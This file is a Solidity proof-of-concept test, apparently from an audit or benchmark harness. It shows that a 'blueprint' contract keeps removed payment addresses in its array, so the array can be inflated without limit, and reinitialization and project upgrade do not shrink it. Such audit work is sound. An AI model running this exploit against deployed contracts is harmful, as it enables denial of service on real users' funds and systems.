// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9007_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        uint256 n = 50;
        _inflate(n);

        uint256 lenBefore = blueprint.getPaymentAddresses().length;
        assertEq(lenBefore, n, "removed payment addresses remain in array");

        // Attempt to shrink via reinitialization (reinitializer(5) should revert)
        (bool okInit,) = address(blueprint).call(abi.encodeWithSignature("initialize()"));
        okInit; // either way, array must not shrink

        // Attempt to shrink via upgradeProject
        bytes32 pid = blueprint.createProjectID();
        blueprint.upgradeProject(pid);

        uint256 lenAfter = blueprint.getPaymentAddresses().length;
        assertEq(lenAfter, lenBefore, "no path shrinks paymentAddressesMp");

        address[] memory addrs = blueprint.getPaymentAddresses();
        assertEq(addrs.length, n, "inflated array persists");
    }

    function _inflate(uint256 n) private {
        for (uint256 i = 0; i < n; i++) {
            blueprint.addPaymentAddress(address(uint160(0x1000 + i)));
        }
        for (uint256 i = 0; i < n; i++) {
            blueprint.removePaymentAddress(address(uint160(0x1000 + i)));
        }
    }
}
